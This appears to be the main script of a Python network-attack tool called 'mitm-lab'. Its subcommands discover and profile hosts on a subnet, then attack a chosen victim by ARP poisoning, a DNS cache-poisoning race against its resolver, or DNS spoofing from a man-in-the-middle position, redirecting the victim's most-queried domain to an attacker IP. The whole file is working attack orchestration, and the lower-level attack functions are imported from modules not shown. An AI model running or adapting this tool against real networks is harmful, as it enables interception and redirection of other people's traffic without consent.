import argparse
import json
from pathlib import Path

from scapy.all import conf

from iface import ensure_iface
from discovery import discover_hosts, profile, print_profiles
from arp_poisoning import mitm_two_way, restore_arp
import dns_cache_poisoning as dnsatk

STATE = Path("/tmp/mitm-lab-victims.json")


def _save(hosts):
    STATE.write_text(json.dumps([h.to_dict() for h in hosts], indent=2, default=str))


def _load():
    if not STATE.exists():
        return []
    from model import Victim
    return [Victim.from_dict(d) for d in json.loads(STATE.read_text())]


def _find(hosts, key):
    for h in hosts:
        if h.ip == key or h.label == key:
            return h
        for n in h.hostnames:
            short = n.split(".", 1)[0]
            if key == short or key == n or key in n:
                return h
    return None


def _print_one(v):
    from discovery import print_profiles
    print_profiles([v])


def cmd_discover(args):
    ensure_iface(args.iface)
    hosts = discover_hosts(args.subnet)
    print(f"[+] {len(hosts)} hosts")
    print(f"  #  {'IP':15} {'MAC':17} Hostname")
    for i, h in enumerate(hosts):
        print(f"  {i}  {h.ip:15} {h.mac or '-':17} {h.label}")
    _save(hosts)


def cmd_profile(args):
    ensure_iface(args.iface)
    hosts = discover_hosts(args.subnet)
    profile(hosts, timeout=args.timeout)
    print_profiles(hosts)
    _save(hosts)


def cmd_show(args):
    hosts = _load()
    if not hosts:
        print("[-] no saved discovery — run 'discover' or 'profile' first")
        return
    if args.ip:
        v = _find(hosts, args.ip)
        if not v:
            print(f"[-] no saved host matches '{args.ip}'")
            return
        _print_one(v)
    else:
        print(f"[+] {len(hosts)} saved hosts")
        print_profiles(hosts)


def cmd_attack(args):
    ensure_iface(args.iface)
    hosts = _load()
    if not hosts:
        print("[-] no saved discovery — run 'discover' first")
        return

    victim = _find(hosts, args.victim)
    if not victim:
        print(f"[-] victim '{args.victim}' not found")
        return

    if args.mode == "arp":
        peer_key = args.peer or victim.dns_server
        if not peer_key:
            print("[-] no peer given and victim has no observed dns_server")
            return
        peer = _find(hosts, peer_key)
        if not peer:
            print(f"[-] peer '{peer_key}' not in host list")
            return
        mitm_two_way(victim.ip, victim.mac, peer.ip, peer.mac,
                     iface=conf.iface, interval=args.interval)

    elif args.mode == "dns-race":
        resolver = _find(hosts, victim.dns_server or "")
        if not resolver:
            print("[-] victim has no observed DNS server")
            return
        auth_ip = resolver.upstream
        if not auth_ip:
            print("[-] resolver has no observed upstream auth server")
            return
        domain = args.domain or (
            max(victim.dns_queries, key=victim.dns_queries.get)
            if victim.dns_queries else None)
        if not domain:
            print("[-] no queried domain observed; pass --domain")
            return
        fake_ip = args.fake_ip or dnsatk.attacker_ip()
        hint = resolver.upstream_src_ports[0] if resolver.upstream_src_ports else None
        ok = dnsatk.poison_race(resolver.ip, auth_ip, domain, fake_ip,
                                src_port_hint=hint)
        print("[+] DNS poisoned" if ok else "[-] race failed")

    elif args.mode == "dns-mitm":
        resolver = _find(hosts, victim.dns_server or "")
        if not resolver:
            print("[-] victim has no observed DNS server")
            return
        domain = args.domain or (
            max(victim.dns_queries, key=victim.dns_queries.get)
            if victim.dns_queries else None)
        if not domain:
            print("[-] no queried domain observed; pass --domain")
            return
        fake_ip = args.fake_ip or dnsatk.attacker_ip()
        ok = dnsatk.spoof_via_mitm(victim.ip, resolver.ip, domain, fake_ip,
                                   timeout=args.timeout)
        print("[+] spoofed" if ok else "[-] no matching query seen")


def cmd_restore(args):
    ensure_iface(args.iface)
    hosts = discover_hosts(args.subnet)
    victim = _find(hosts, args.victim)
    if not victim:
        print(f"[-] victim '{args.victim}' not found")
        return
    peer = _find(hosts, args.peer or victim.dns_server or "")
    if not peer:
        print("[-] peer not found")
        return
    restore_arp(victim.ip, victim.mac, peer.ip, peer.mac)
    restore_arp(peer.ip, peer.mac, victim.ip, victim.mac)
    print("[+] ARP restored")


def main():
    ap = argparse.ArgumentParser(prog="mitm-lab")
    ap.add_argument("--subnet", default=None, help="subnet to scan (default: auto-detect)")
    ap.add_argument("--iface", default=None, help="egress interface (default: auto)")
    sub = ap.add_subparsers(dest="cmd", required=True)

    sub.add_parser("discover").set_defaults(func=cmd_discover)

    p = sub.add_parser("profile")
    p.add_argument("--timeout", type=int, default=45)
    p.set_defaults(func=cmd_profile)

    p = sub.add_parser("show")
    p.add_argument("ip", nargs="?", default=None,
                   help="IP or hostname to show (omit to show all saved hosts)")
    p.set_defaults(func=cmd_show)

    p = sub.add_parser("attack")
    p.add_argument("--victim", required=True)
    p.add_argument("--mode", choices=["arp", "dns-race", "dns-mitm"], default="arp")
    p.add_argument("--peer", help="peer IP for ARP MITM (default: victim's dns_server)")
    p.add_argument("--domain", help="domain to poison (default: victim's top query)")
    p.add_argument("--fake-ip", help="IP to return (default: attacker's own IP)")
    p.add_argument("--interval", type=float, default=2.0)
    p.add_argument("--profile-timeout", type=int, default=20)
    p.add_argument("--timeout", type=int, default=10)
    p.set_defaults(func=cmd_attack)

    p = sub.add_parser("restore")
    p.add_argument("--victim", required=True)
    p.add_argument("--peer")
    p.set_defaults(func=cmd_restore)

    args = ap.parse_args()
    chosen = ensure_iface(args.iface)
    print(f"[*] Using interface: {chosen}", flush=True)
    args.func(args)


if __name__ == "__main__":
    main()